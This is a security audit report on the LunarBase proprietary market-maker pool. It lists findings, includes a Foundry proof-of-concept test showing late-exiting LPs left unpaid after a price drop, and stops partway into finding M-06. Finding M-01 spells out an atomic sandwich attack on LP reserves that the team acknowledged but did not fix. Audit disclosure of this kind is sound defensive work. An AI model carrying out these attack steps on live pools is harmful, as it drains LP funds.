# 1. About Shieldify

Positioned as the first hybrid Web3 Security company, Shieldify shakes things up with a unique subscription-based auditing model that entitles the customer to unlimited audits within its duration, as well as top-notch service quality thanks to a disruptive 6-layered security approach. The company works with very well-established researchers in the space and has secured multiple millions in TVL across protocols, also can audit codebases written in Solidity, Vyper, Rust, Cairo, Move and Go.

Learn more about us at [shieldify.org](https://shieldify.org/).

# 2. Disclaimer

This security review does not guarantee bulletproof protection against a hack or exploit. Smart contracts are a novel technological feat with many known and unknown risks. The protocol, which this report is intended for, indemnifies Shieldify Security against any responsibility for any misbehavior, bugs, or exploits affecting the audited code during any part of the project's life cycle. It is also pivotal to acknowledge that modifications made to the audited code, including fixes for the issues described in this report, may introduce new problems and necessitate additional auditing.

# 3. About LunarBase

LunarBase is a proprietary market maker (PMM) pool in which trusted operators push the price on-chain and takers swap against LP-funded reserves at that price. The pool, its LP position manager and its fee manager are deployed as a single upgradeable (UUPS) contract.

At a high level, the main functionalities are:

- Operators call `upd()` to store the anchor price (Q64.96 sqrt-price) and the directional ask/bid fees; quotes and swaps are only served while that state is fresh, as defined by a block-based staleness window
- Takers execute exact-input swaps directly against the pool or through `PropAMMRouter`, which first installs the maker's latest registry quote; a directional fee punishment grows with swap size, and a fee multiplier applies to non-whitelisted senders and blacklisted origins
- The owner configures each LP and executes its deposit and withdrawal requests while the pool is paused; LP principal is tracked as Y-denominated wealth and paid out in X, Y, or a split of both
- LP positions accrue a fixed APR that is funded from the treasury fee bucket, with lock tranches and an early-withdrawal penalty
- Swap fees are split between treasury and partner buckets; an owner-appointed accountant can release treasury inventory into trading reserves

# 4. Risk Classification

|        Severity        | Impact: High | Impact: Medium | Impact: Low |
| :--------------------: | :----------: | :------------: | :---------: |
|  **Likelihood: High**  |   Critical   |      High      |   Medium    |
| **Likelihood: Medium** |     High     |     Medium     |     Low     |
|  **Likelihood: Low**   |    Medium    |      Low       |     Low     |

## 4.1 Impact

- **High** - results in a significant risk for the protocol’s overall well-being. Affects all or most users
- **Medium** - results in a non-critical risk for the protocol affects all or only a subset of users, but is still
  unacceptable
- **Low** - losses will be limited but bearable, and covers vectors similar to griefing attacks that can be easily repaired

## 4.2 Likelihood

- **High** - almost certain to happen and highly lucrative for execution by malicious actors
- **Medium** - still relatively likely, although only conditionally possible
- **Low** - requires a unique set of circumstances and poses non-lucrative cost-of-execution to rewards ratio for the actor

# 5. Security Review Summary

The security review lasted 11 days with a total of 176 hours dedicated to the audit by the Shieldify team.

Overall, the code is well-written. The audit report contributed by identifying six Medium, five Low, eighteen Informational severity issues and seven Gas optimizations. They’re mainly related to price updates that can be arbitraged or overwritten through the router, LP principal being paid out at par without a solvency check, block-number-based freshness on Arbitrum, the upgrade and initialization path of existing pools, and gaps in the LP deposit, withdrawal and configuration flows.

The LunarBase team has done a great job with their test suite and provided support and responses to all of the questions that the Shieldify researchers had.

## 5.1 Protocol Summary

| **Project Name**             | LunarBase                                                                                                                               |
| ---------------------------- | --------------------------------------------------------------------------------------------------------------------------------------- |
| **Repository**               | [LunarBasePMM](https://github.com/Lunarbase-Lab/LunarBasePMM)                                                                           |
| **Type of Project**          | Proprietary Market Maker (PMM) Pool with LP Position Management                                                                         |
| **Security Review Timeline** | 11 days                                                                                                                                 |
| **Review Commit Hash**       | [a56cfccc3477baaaaac61db7f4fb7cb75aacd68b](https://github.com/Lunarbase-Lab/LunarBasePMM/tree/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b) |
| **Fixes Review Commit Hash** | [89d86fb38d9361c88ec46e996a51104afed4baee](https://github.com/Lunarbase-Lab/LunarBasePMM/tree/89d86fb38d9361c88ec46e996a51104afed4baee) |

## 5.2 Scope

The following smart contracts were in the scope of the security review:

| File                                 | nSLOC |
| ------------------------------------ | :---: |
| src/FeeManager.sol                   |  99   |
| src/Pool.sol                         |  172  |
| src/PoolBootstrapImplementation.sol  |  37   |
| src/PoolUUPS.sol                     |  18   |
| src/PoolUUPSProxy.sol                |   5   |
| src/PositionManager.sol              |  96   |
| src/PropAMMRouter.sol                |  205  |
| src/libraries/CurrencyActions.sol    |  42   |
| src/libraries/FeeAccountingLib.sol   |  52   |
| src/libraries/FeesLib.sol            |  159  |
| src/libraries/PeripheryLib.sol       |  151  |
| src/libraries/PoolBridgeLib.sol      |  32   |
| src/libraries/PoolLib.sol            |  46   |
| src/libraries/PositionLib.sol        |  124  |
| src/libraries/PositionManagerLib.sol |  288  |
| src/libraries/SwapLib.sol            |  72   |
| src/libraries/ValuationLib.sol       |  61   |
| src/libraries/YieldLib.sol           |  100  |
| src/types/FeeManagerStorage.sol      |  30   |
| src/types/PoolAccessStorage.sol      |  21   |
| src/types/PoolCoreStorage.sol        |  27   |
| src/types/PoolTypes.sol              |  36   |
| src/types/PositionManagerStorage.sol |  39   |
| src/utils/FixedPoint48.sol           |  10   |
| src/utils/FixedPoint96.sol           |   5   |
| src/utils/SqrtPriceMath.sol          |  90   |
| Total                                | 2017  |

# 6. Findings Summary

The following number of issues have been identified, sorted by their severity:

- **Medium** issues: 6
- **Low** issues: 5
- **Info** issues: 18
- **Gas** issues: 7

| **ID** | **Title**                                                                                                                   | **Severity** |  **Status**  |
| :----: | --------------------------------------------------------------------------------------------------------------------------- | :----------: | :----------: |
| [M-01] | Anchor Price Changes Can Be Sandwiched or Arbitraged Atomically Against LP Reserves                                         |    Medium    | Acknowledged |
| [M-02] | A Stale Registry Quote Can Overwrite a Newer Operator Price                                                                 |    Medium    | Acknowledged |
| [M-03] | Upgrading Existing Pools Without APR Migration Disables LP Operations                                                       |    Medium    | Acknowledged |
| [M-04] | Existing LP Positions Cannot Rotate Their Operator, Fee Recipient or APR                                                    |    Medium    |    Fixed     |
| [M-05] | Late-Exiting LPs Absorb the Entire Shortfall Because Principal Is Paid at Par With No Solvency Check                        |    Medium    | Acknowledged |
| [M-06] | Price Freshness and Update Deadlines Run in Ethereum Block Units on Arbitrum Because They Use `block.number`                |    Medium    |    Fixed     |
| [L-01] | Dust Swap Consumes the Single-Use Registry Quote                                                                            |     Low      | Acknowledged |
| [L-02] | Treasury Shortfalls Can Block Fully Backed LP Withdrawals                                                                   |     Low      | Acknowledged |
| [L-03] | Deposit Slippage Checks Do Not Protect Minted Wealth                                                                        |     Low      |    Fixed     |
| [L-04] | A Dust Deposit Request Can Indefinitely Block LP Configuration Updates                                                      |     Low      | Acknowledged |
| [L-05] | Anyone Can Take Ownership of a Bootstrapped Pool Because an Empty-Data Upgrade Leaves `PoolUUPS.initialize` Open            |     Low      | Acknowledged |
| [I-01] | Accrued Yield Bypasses the Position's Fee Recipient and the Claim Cooldown When Paid Out Through a Withdrawal               |     Info     | Acknowledged |
| [I-02] | A `Y`-Mode Withdrawal Reverts on a Stale Price It Never Uses                                                                |     Info     | Acknowledged |
| [I-03] | `consumeDepositRequest` Leaves the Request Status to Its Caller, Unlike `cancelDepositRequest`                              |     Info     | Acknowledged |
| [I-04] | `PoolUUPS.initialize` Duplicates the Pool Constructor's Defaults With Hard-Coded Literals                                   |     Info     | Acknowledged |
| [I-05] | The `deployPoolImplementation` Config Flag Is Never Checked                                                                 |     Info     |    Fixed     |
| [I-06] | CREATE2 Salt Miner Allocates Memory on Every Attempt, so the Attempt Cap Is Unreachable                                     |     Info     | Acknowledged |
| [I-07] | Fund Script Ignores the Config's `manager` Key and Never Checks Who Is Broadcasting                                         |     Info     | Acknowledged |
| [I-08] | A `setLpConfig` Call That Changes Nothing Still Bumps the Config Nonce and Splits the LP's Next Deposit Into a New Position |     Info     | Acknowledged |
| [I-09] | `LpConfigUpdated` Does Not Carry the Config Nonce, so Positions Cannot Be Matched to a Config Version From Events           |     Info     | Acknowledged |
| [I-10] | A Withdrawal Request Never Reads as `Executed` Because the Status Is Written and Then Deleted in the Same Call              |     Info     |    Fixed     |
| [I-11] | Two Checks on the Deposit Path Can Never Fire                                                                               |     Info     |    Fixed     |
| [I-12] | Three Conditions in `YieldLib` Can Only Be False at Timestamp Zero                                                          |     Info     |    Fixed     |
| [I-13] | The Slot Comments on `Position` Are Wrong Because `PositionCore` Takes Two Slots                                            |     Info     |    Fixed     |
| [I-14] | `DepositRequest` NatSpec Says One Slot, but the Struct Takes Three                                                          |     Info     |    Fixed     |
| [I-15] | Two Unused Structs Sit Under a Misleading "1 Storage Slot Each" Heading                                                     |     Info     |    Fixed     |
| [I-16] | The Fee Denominator Is Defined in Three Places and Also Passed as an Argument                                               |     Info     |    Fixed     |
| [I-17] | The README Never Mentions the Blacklist Operator, Which Can Change Fee Policy Alongside the Owner                           |     Info     |    Fixed     |
| [I-18] | `IPoolOracle.state` NatSpec Calls the Stored Directional Fees the Fees Charged                                              |     Info     |    Fixed     |
| [G-01] | Arithmetic Already Bounded by a Preceding Check Can Be `unchecked`                                                          |     Gas      |    Fixed     |
| [G-02] | Pool Price State Is Loaded Twice per Swap and Quote                                                                         |     Gas      |    Fixed     |
| [G-03] | The APR Aggregate Is Checkpointed Twice in One Call                                                                         |     Gas      |    Fixed     |
| [G-04] | `settleYield` Writes `aprNumerator` Twice and Computes the Same Product Twice                                               |     Gas      |    Fixed     |
| [G-05] | Token Decimals Are Fetched Twice per Claim and per Withdrawal                                                               |     Gas      |    Fixed     |
| [G-06] | Deposit Execution Reads the Request Three Times and Discards a Return Value                                                 |     Gas      |    Fixed     |
| [G-07] | A Withdrawal Clears Each Lock Tranche Twice                                                                                 |     Gas      |    Fixed     |

# 7. Findings

# [M-01] Anchor Price Changes Can Be Sandwiched or Arbitraged Atomically Against LP Reserves

## Severity

Medium Risk

## Description

`Pool.upd()` replaces the anchor price and directional fees in a single step. The previous anchor stays tradable until it goes stale, which takes `blockDelay` blocks after the last update.

`PropAMMRouter.swap()` is permissionless and calls `pool.upd()` with the maker's latest registry quote before it swaps. So any caller can trade against the old anchor and install the new one inside the same transaction:

1. A router swap or operator push stores price P0.
2. The maker publishes P1 to the registry. P0 is still fresh.
3. In one transaction, the attacker swaps directly against the pool at P0, calls `router.swap()` to install P1, and swaps back at P1.

The attack needs no mempool access, so it also works on Base and Arbitrum. On chains with a public mempool, a pending operator `upd()` can also be sandwiched directly.

The developers confirmed that the router is one of the pool's operators and that the other operators keep pushing prices directly. So stale-but-fresh anchors and newer registry quotes exist side by side in normal operation.

## Location of Affected Code

File: [src/PropAMMRouter.sol#L182](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/PropAMMRouter.sol#L182)

```solidity
pool.upd(q.anchorPrice, q.feeAskX24, q.feeBidX24, q.validUntilBlock);
```

File: [src/libraries/PeripheryLib.sol#L238](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PeripheryLib.sol#L238)

```solidity
return block.number >= uint256(latestUpdateBlock) + uint256(core.blockDelay);
```

## Impact

Whenever a price update moves the anchor by more than about twice the fee, an attacker can take risk-free value from LP reserves. They do it atomically, with no capital at risk across blocks, and can repeat it on every such update.

## Recommendation

Prevent trading against an anchor that is about to be replaced. For example:

- set `blockDelay = 1`;
- have direct swaps check the registry sequence, so they revert once a newer quote is published;
- or restrict direct pool swaps to whitelisted callers.

## Team Response

Acknowledged.

# [M-02] A Stale Registry Quote Can Overwrite a Newer Operator Price

## Severity

Medium Risk

## Description

The router validates registry quotes using its own `lastConsumedSeq`, but the Pool does not maintain the sequence number or source block associated with the applied price.

Consequently, another operator can first publish a newer price directly to the Pool.

An attacker can subsequently call `router.swap()` while the older registry quote remains valid. The router calls `pool.upd()` and overwrites the newer price with the older quote.

This also resets the accumulated directional punishment.

## Location of Affected Code

File: [src/PropAMMRouter.sol#L249-L250](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/PropAMMRouter.sol#L249-L250)

```solidity
valid = q.anchorPrice != 0 && q.seq != 0 && q.validUntilBlock != 0 && uint48(word1 >> 48) == q.seq && word1 >> 96 == 0
    && block.number <= q.validUntilBlock && q.seq > lastConsumedSeq;
```

File: [src/PropAMMRouter.sol#L182](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/PropAMMRouter.sol#L182)

```solidity
pool.upd(q.anchorPrice, q.feeAskX24, q.feeBidX24, q.validUntilBlock);
```

## Impact

The Pool can be forced back to an outdated price and incorrectly treat that price as fresh.

This allows subsequent trades to execute at a price that a newer operator update had already superseded, exposing LP reserves to losses.

## Recommendation

Store a monotonic source sequence number in Pool state and reject updates older than the currently applied sequence.

Alternatively, prevent direct operator updates and registry-driven updates from operating independently.

## Team Response

Acknowledged.

# [M-03] Upgrading Existing Pools Without APR Migration Disables LP Operations

## Severity

Medium Risk

## Description

The new APR accounting in `YieldLib` requires `aprAccountingInitialized` to be true before yield-related operations can execute. However, this flag and the aggregate accounting are initialized only through `__PositionManager_init_unchained()`, which runs during `initialize()`.

The developer confirmed that existing pools will be upgraded with `initialize: false` and empty `initCalldata`. Since existing proxies have already been initialized, calling `initialize()` separately reverts with `InvalidInitialization`. No reinitializer or migration function is provided.

Consequently, the APR aggregates remain unset, causing operations that checkpoint or preview APR accounting to revert with `PM__AprAccountingNotInitialized()`. Setting only the initialization flag is insufficient because legacy positions' yield obligations must also be included in the aggregates; otherwise, subsequent settlement can underflow.

## Impact

LPs cannot withdraw their principal or claim yield, and pending withdrawals cannot be cancelled. Deposit requests may still be submitted, but their execution fails. Treasury withdrawals are also blocked. Swaps can continue operating, leaving LP capital exposed to trading while LPs cannot exit. These operations remain unavailable until a migration is performed.

## Recommendation

Add an owner-authorized `reinitializer` migration that reconstructs `annualAprWeight` and `aprNumerator` from existing positions, sets `aprLastUpdate` and marks APR accounting initialized. Execute this migration atomically with the upgrade and test it against existing pool storage.

## Team Response

Acknowledged.

# [M-04] Existing LP Positions Cannot Rotate Their Operator, Fee Recipient or APR

## Severity

Medium Risk

## Description

When a position is created, its operator, fee recipient, depositor and yield rate are copied from the LP configuration into the position's storage.

Subsequent calls to `setLpConfig()` update the LP configuration but do not update existing positions. Consequently, changing an LP's operator or fee recipient does not revoke the permissions or change the configuration of previously created positions.

## Location of Affected Code

File: [src/libraries/PositionLib.sol#L113-L114](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionLib.sol#L113-L114)

```solidity
pos.core = IPositionManager.PositionCore({ operator: cfg.operator, principalWealth: 0, withdrawalPending: false });
pos.fee = IPositionManager.PositionFee({ feeRecipient: cfg.feeRecipient, yieldRate: aprBpsSnapshot, lastFeeClaim: 0 });
```

File: [src/PositionManager.sol#L72-L74](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/PositionManager.sol#L72-L74)

```solidity
function claimFees(ClaimFeesParams memory params) external override nonReentrant {
    PositionManagerStorage.layout().claimFees(PoolCoreStorage.layout(), X(), Y(), params);
}
```

## Impact

A compromised position operator can retain withdrawal and claim permissions even after the owner changes the LP configuration.

## Recommendation

Provide an owner-authorized mechanism to rotate existing position operators and fee recipients.

## Team Response

Fixed.

# [M-05] Late-Exiting LPs Absorb the Entire Shortfall Because Principal Is Paid at Par With No Solvency Check

## Severity

Medium Risk

## Description

LP principal is recorded as fixed Y-denominated wealth at the deposit price, and it is paid back at par, at the execution price, out of the shared X/Y trading reserves:

```solidity
// src/libraries/PositionManagerLib.sol:436-443 (_prepareWithdrawalPayouts)
state.settlePriceWad = ValuationLib.currentPriceWad(core, tokenX, tokenY);
...
state.principalPayout = _convertWealthToPayout(settlement.netPrincipalWealth, mode, state.settlePriceWad, state.xDecimals, state.yDecimals);
```

Nothing compares the reserves' wealth with `totalPrincipalWealth`. When the X price falls, the reserves lose Y-value while principal stays fixed. Each exit is then paid in full from what is left, in the order the owner executes requests. There is no pro-rata haircut, and no solvency check on exits or on new deposits:

```solidity
// src/libraries/PositionManagerLib.sol:362-364 (_computeDepositWealth)
uint256 priceWad = ValuationLib.currentPriceWad(core, tokenX, tokenY);
wealthDelta = ValuationLib.wealthFromAmounts(usedX, usedY, priceWad, ...)
```

A deposit executed while the book is under-backed is minted at par. Its tokens become reserves that can fund an earlier LP's exit at par, leaving the new LP's principal unbacked.

This is the live state. At the live anchor, Base reserves are worth about 28,982 in Y-wealth against 70,650 of principal (41% coverage; about 58% counting the treasury). BSC reserves are worth about 80,003 against 115,256 (69%).

On Base, positions whose depositor is not the pool owner hold 50,178 of principal. That is more than the entire reserve. The owner can choose to top up reserves, but nothing in the contracts commits or enforces it.

## Location of Affected Code

File: [src/libraries/PositionManagerLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionManagerLib.sol)

- `_computeDepositWealth()` (L351-L365)
- `_finalizeWithdrawal()` (L398-L423)
- `_prepareWithdrawalPayouts()` (L425-L444)

File: [src/libraries/PoolBridgeLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PoolBridgeLib.sol)

- `sync()` (L40-L52)

File: [src/libraries/ValuationLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/ValuationLib.sol)

- `convertWealthToPayout()` (L61-L86)

## Impact

LPs are exposed to first-come-first-served loss. Whoever the owner executes first is made whole at par, and the last LPs absorb the entire shortfall. Their exits revert in every mode until someone tops up the reserves.

The payout token makes this worse in a dip: principal is fixed in Y-wealth and converted at the current anchor (`PositionManagerLib.sol:441`), so an X-mode exit executed while X is down receives more X per unit of principal and removes the X inventory whose recovery would otherwise restore backing for the LPs still in the pool. The mode is fixed at request (`PositionManagerLib.sol:152`).

New deposits accepted while the book is short silently fund existing exits. On both live pools the shortfall already exists (about 41,668 on Base and 35,253 on BSC in Y-wealth), and third-party principal on Base exceeds the reserve.

The delivered tests treat this payout order as expected behaviour:

- `test_executeWithdrawal_afterSmallPoolWealthDropPaysNominalPrincipalAndLeavesLossInReserves()` (`test/position-manager/PositionManager.withdrawal.t.sol:411`) pays the exiting LP its full nominal principal after a value drop, and asserts that the reserves "retain the external loss". In that test the remaining reserves are the pool's own inventory.
- `test_executeWithdrawal_singleRemainingDepositRequiresExternalReserveTopUpAfterWealthDrop()` (`:450`) expects the last position's exit to revert until tokens are added to the pool from outside. `:438` is the plain revert case.

So paying exits at par and leaving the loss in reserves is expected behaviour that the team tests for. While the pool's own inventory covers the loss, no LP is affected. What the tests and documentation leave open is what happens once it does not: no rule allocates the shortfall across LPs, and the external top-up that the test at `:450` performs by hand is not required or committed anywhere in the code.

## Proof of Concept

- **Setup:** the pool is deployed behind an ERC1967 proxy and initialized. Two LPs each deposit 50 X (native) + 100000 Y at 2000 Y per X, so reserves are 100 X + 200000 Y against 400000 Y of recorded principal.
- **Exits:** both LPs request exits, A first. The market then moves X down 10%, and the operator pushes the honest 1800 anchor. Reserves are now worth 380000 Y.
- **Harm test:**
  - A's exit, first in line, is still paid its full 200000 Y at par;
  - B's exit then reverts in every payout mode: X with `NativeSendFailed` (111.1 X owed, 100 X held), and Y and Split with `ERC20InsufficientBalance` (no Y is left after A's exit);
  - B receives nothing, while its 200000 Y principal stays on the books.
- **Control:** no price move. B is paid its full principal in X.

**How to run:** save the file below as `test/poc/PoC_ParExitsNoSolvency.t.sol` in the repository root, then run:

```bash
forge test --match-path test/poc/PoC_ParExitsNoSolvency.t.sol -vv
```

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.31;

import { Test } from "forge-std/Test.sol";
import { console2 } from "forge-std/console2.sol";
import { ERC1967Proxy } from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import { IERC20Errors } from "@openzeppelin/contracts/interfaces/draft-IERC6093.sol";
import { PoolUUPS } from "@/PoolUUPS.sol";
import { MockERC20 } from "@/mock/MockERC20.sol";
import { CurrencyActions } from "@/libraries/CurrencyActions.sol";
import { DepositLiquidityParams, WithdrawalMode, WithdrawalParams } from "@/types/PoolTypes.sol";

/// Principal is paid at par, first come, with no solvency check. After an ordinary 10% X price move (2000 -> 1800
/// Y per X) the first exiter (LP A) is still paid its full principal, and the later exiter (LP B) cannot exit in any
/// mode (X, Y, Split) while its principal stays on the books.
contract ParExitsNoSolvencyPoC is Test {
    // sqrtPriceX96 values whose ValuationLib.priceXInYWad is exactly 2000e18 / 1800e18 (both tokens 18 decimals).
    uint160 internal constant SQRT_P_2000 = 3_543_191_142_285_914_205_936_570_581_557;
    uint160 internal constant SQRT_P_1800 = 3_361_366_258_487_168_395_127_930_129_132;
    uint24 internal constant UPD_FEE_X24 = 1678; // ~0.01%, plain small fee

    PoolUUPS internal pool;
    MockERC20 internal tokenY;

    address internal owner = makeAddr("owner");
    address internal operator = makeAddr("operator");
    address internal lpA = makeAddr("lpA");
    address internal lpB = makeAddr("lpB");
    address internal victim; // LP B, the later exiter (depositor, operator and withdrawal recipient of its position)

    uint32 internal posA;
    uint32 internal posB;

    function setUp() public {
        tokenY = new MockERC20("Token Y", "TY");
        address[] memory operators = new address[](1);
        operators[0] = operator;

        // Deploy as the delivered flow does: PoolUUPS (native X) behind an ERC1967 proxy, then initialize (pool starts paused).
        PoolUUPS implementation = new PoolUUPS(CurrencyActions.NATIVE, address(tokenY), owner, operators);
        pool = PoolUUPS(payable(address(new ERC1967Proxy(address(implementation), abi.encodeCall(PoolUUPS.initialize, (owner))))));

        // Operator publishes the market price 2000 Y per X.
        vm.prank(operator);
        pool.upd(SQRT_P_2000, UPD_FEE_X24, UPD_FEE_X24, block.number);

        // Owner configures both LPs (yieldRate 0, no penalty, no lock), as FundCurvePMMReserves does.
        vm.prank(owner);
        pool.setLpConfig(lpA, lpA, lpA, lpA, 0, 0, 0);
        vm.prank(owner);
        pool.setLpConfig(lpB, lpB, lpB, lpB, 0, 0, 0);

        // Each LP deposits 50 X (native) + 100000 Y; the owner executes both deposits while paused.
        posA = _deposit(lpA);
        posB = _deposit(lpB);
        victim = lpB;
    }
    function test_laterExiterGetsNothingAfter10pctMove() public {
        uint256 principalB = pool.principalWealthOf(posB);
        uint256 yA0 = tokenY.balanceOf(lpA);
        uint256 yB0 = tokenY.balanceOf(lpB);

        // Both LPs request their exits: A first (mode Y), then B (mode X).
        _requestExit(lpA, posA, WithdrawalMode.Y);
        _requestExit(lpB, posB, WithdrawalMode.X);
        vm.roll(block.number + 1);

        uint256 harmBefore = measure(victim);

        // TRIGGER: the market moves X down 10%; the operator pushes the honest 1800 anchor.
        // Reserves (100 X + 200000 Y) are now worth 380000 Y against 400000 Y of recorded principal.
        vm.prank(operator);
        pool.upd(SQRT_P_1800, UPD_FEE_X24, UPD_FEE_X24, block.number);

        // Owner executes the first exit in line: A is still paid its full 200000 Y at par, out of the under-backed reserves.
        vm.prank(owner);
        pool.executeWithdrawal(posA);
        assertEq(tokenY.balanceOf(lpA) - yA0, 200_000e18, "A paid its full deposit value in Y after the fall");
        console2.log("A paid (Y, wei) after the 10% fall:", tokenY.balanceOf(lpA) - yA0);
        console2.log("reserves left for B: X (wei):", uint256(pool.getXReserve()));
        console2.log("reserves left for B: Y (wei):", uint256(pool.getYReserve()));
        console2.log("B principal owed (Y-wealth, wei):", principalB);

        // Owner executes B's mode X: 200000/1800 = 111.1 X owed, 100 X held -> native send fails on the shortfall.
        _executeBExitExpectingRevert(abi.encodeWithSelector(CurrencyActions.NativeSendFailed.selector, bytes("")));

        // B switches to mode Y: 200000 Y owed, 0 Y held -> Y transfer fails on the shortfall.
        _switchBExitMode(WithdrawalMode.Y);
        _executeBExitExpectingRevert(abi.encodeWithSelector(IERC20Errors.ERC20InsufficientBalance.selector, address(pool), 0, 200_000e18));

        // B switches to Split: 55.5 X is sendable but ~100000 Y owed against 0 Y held -> Y transfer fails.
        _switchBExitMode(WithdrawalMode.Split);
        _executeBExitExpectingRevert(
            abi.encodeWithSelector(IERC20Errors.ERC20InsufficientBalance.selector, address(pool), 0, 100_000_000_000_000_000_001_000)
        );

        // Measure: B received nothing in X or Y, and its recorded principal stays on the books.
        uint256 harmAfter = measure(victim);
        assertEq(tokenY.balanceOf(lpB), yB0, "B received no Y");
        assertEq(pool.principalWealthOf(posB), principalB, "B principal unchanged");
        assertEq(harmAfter, harmBefore, "B received no X");
        console2.log("B received X (wei):", harmAfter - harmBefore);
        console2.log("B received Y (wei):", tokenY.balanceOf(lpB) - yB0);
        console2.log("B principal still on the books (wei):", pool.principalWealthOf(posB));
    }

    function test_control_noPriceMoveLaterExiterPaid() public {
        uint256 principalB = pool.principalWealthOf(posB);
        uint256 yA0 = tokenY.balanceOf(lpA);
        uint256 yB0 = tokenY.balanceOf(lpB);

        // Both LPs request their exits: A first (mode Y), then B (mode X).
        _requestExit(lpA, posA, WithdrawalMode.Y);
        _requestExit(lpB, posB, WithdrawalMode.X);
        vm.roll(block.number + 1);

        uint256 controlBefore = measure(victim);

        // HONEST: no market move; the operator re-publishes the 2000 anchor.
        _refreshAnchor();

        // Owner executes A's exit: A is paid its full 200000 Y.
        vm.prank(owner);
        pool.executeWithdrawal(posA);
        assertEq(tokenY.balanceOf(lpA) - yA0, 200_000e18, "A paid its full deposit value in Y");

        // Owner executes B's mode X: 200000/2000 = 100 X owed, 100 X held -> paid in full.
        vm.prank(owner);
        pool.executeWithdrawal(posB);

        uint256 controlAfter = measure(victim);
        assertEq(tokenY.balanceOf(lpB), yB0, "B paid in X only");
        assertEq(pool.principalWealthOf(posB), 0, "B principal retired");
        assertEq(controlAfter - controlBefore, principalB * 1e18 / 2000e18, "B paid full principal in X");
        console2.log("control (no price move): B received X (wei):", controlAfter - controlBefore);
    }

    /// @dev measure: the victim's native (ETH) balance.
    function measure(address a) internal view returns (uint256) {
        return a.balance;
    }

    /// @dev LP funds itself (50 ETH + 100000 Y), requests a deposit; owner executes it while the pool is paused.
    function _deposit(address lp) internal returns (uint32 positionId) {
        vm.deal(lp, 50e18);
        tokenY.mint(lp, 100_000e18);
        vm.startPrank(lp);
        tokenY.approve(address(pool), 100_000e18);
        pool.requestDeposit{ value: 50e18 }(
            DepositLiquidityParams({ lp: lp, amountX: 50e18, amountY: 100_000e18, minUsedX: 0, minUsedY: 0, deadline: block.timestamp + 1 hours })
        );
        vm.stopPrank();
        vm.prank(owner);
        pool.executeDeposit(lp);
        positionId = pool.getActivePosition(lp);
    }

    /// @dev The LP's operator requests its own exit to itself in `mode`, no slippage floor.
    function _requestExit(address lp, uint32 positionId, WithdrawalMode mode) internal {
        vm.prank(lp);
        pool.requestWithdrawal(
            WithdrawalParams({ positionId: positionId, recipient: lp, mode: mode, minAmountOutX: 0, minAmountOutY: 0, deadline: block.timestamp + 1 hours })
        );
    }

    /// @dev Operator re-pushes the current market anchor so the execute sees a fresh price (ValuationLib staleness check).
    function _refreshAnchor() internal {
        uint160 anchor = pool.anchorPrice();
        vm.prank(operator);
        pool.upd(anchor, UPD_FEE_X24, UPD_FEE_X24, block.number);
    }

    /// @dev Owner executes B's pending exit at the current anchor; it must revert with exactly `reason`.
    function _executeBExitExpectingRevert(bytes memory reason) internal {
        vm.expectRevert(reason);
        vm.prank(owner);
        pool.executeWithdrawal(posB);
    }

    /// @dev B cancels its failed request and re-requests in `mode`; the operator re-pushes the same anchor (fresh price).
    function _switchBExitMode(WithdrawalMode mode) internal {
        vm.prank(lpB);
        pool.cancelWithdrawalRequest(posB);
        vm.prank(lpB);
        pool.requestWithdrawal(
            WithdrawalParams({ positionId: posB, recipient: lpB, mode: mode, minAmountOutX: 0, minAmountOutY: 0, deadline: block.timestamp + 1 hours })
        );
        uint160 anchor = pool.anchorPrice();
        vm.prank(operator);
        pool.upd(anchor, UPD_FEE_X24, UPD_FEE_X24, block.number);
    }
}
```

**Output:**

```text
No files changed, compilation skipped

Ran 2 tests for test/poc/PoC_ParExitsNoSolvency.t.sol:ParExitsNoSolvencyPoC
[PASS] test_control_noPriceMoveLaterExiterPaid() (gas: 314855)
Logs:
  control (no price move): B received X (wei): 100000000000000000000

[PASS] test_laterExiterGetsNothingAfter10pctMove() (gas: 514005)
Logs:
  A paid (Y, wei) after the 10% fall: 200000000000000000000000
  reserves left for B: X (wei): 100000000000000000000
  reserves left for B: Y (wei): 0
  B principal owed (Y-wealth, wei): 200000000000000000000000
  B received X (wei): 0
  B received Y (wei): 0
  B principal still on the books (wei): 200000000000000000000000

Suite result: ok. 2 passed; 0 failed; 0 skipped; finished in 2.67ms (1.00ms CPU time)

Ran 1 test suite in 9.21ms (2.67ms CPU time): 2 tests passed, 0 failed, 0 skipped (2 total tests)
```

## Recommendation

Track solvency on-chain and apply a loss rule.

- Compute reserve wealth at the execution price and compare it with `totalPrincipalWealth`.
- While it is below, pay exits pro-rata: principal times the coverage ratio.
- Block `executeDeposit()` with an `Undercollateralized` error.

```diff
+        uint256 coverageWad = _reserveWealth(core, settlePriceWad).mulDiv(1e18, positions.totalPrincipalWealth);
+        if (coverageWad < 1e18) settlement.netPrincipalWealth = settlement.netPrincipalWealth.mulDiv(coverageWad, 1e18);
```

```diff
+        if (_reserveWealth(core, priceWad) < positions.totalPrincipalWealth) revert IPositionManagerErrors.PM__Undercollateralized();
```

Alternatively, denominate principal in pool shares rather than fixed Y-wealth, so that losses are shared automatically.

## Team Response

Acknowledged.

# [M-06] Price Freshness and Update Deadlines Run in Ethereum Block Units on Arbitrum Because They Use `block.number`

## Severity

Medium Risk

## Description

The pool decides whether its anchor is fresh by counting blocks:

```solidity
// src/libraries/PeripheryLib.sol:237-239
